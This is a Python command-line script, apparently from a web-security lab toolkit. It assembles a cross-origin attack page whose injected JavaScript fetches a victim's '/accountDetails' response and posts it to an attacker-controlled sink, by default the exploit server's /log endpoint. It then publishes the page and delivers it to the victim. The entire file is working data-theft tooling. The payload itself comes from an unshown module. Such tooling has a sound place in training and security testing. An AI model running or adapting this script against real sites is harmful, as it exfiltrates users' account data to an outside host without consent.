#!/usr/bin/env python3
import argparse

from .. import exploit_server
from ..client import base_parser, origin
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("--path", default="/accountDetails")
    ap.add_argument("--sink", help="where the response is posted (default: exploit server /log)")
    ap.add_argument("--no-deliver", action="store_true")
    args = ap.parse_args()
    exploit = origin(args.exploit)
    target = origin(args.url) + args.path
    sink = args.sink if args.sink is not None else exploit.rstrip("/") + "/log"
    body = vectors.SCRIPT.format(js=vectors.exfil(target, sink))
    url = exploit_server.publish(exploit, body, deliver=not args.no_deliver)
    print(url)
    print(body)


if __name__ == "__main__":
    main()
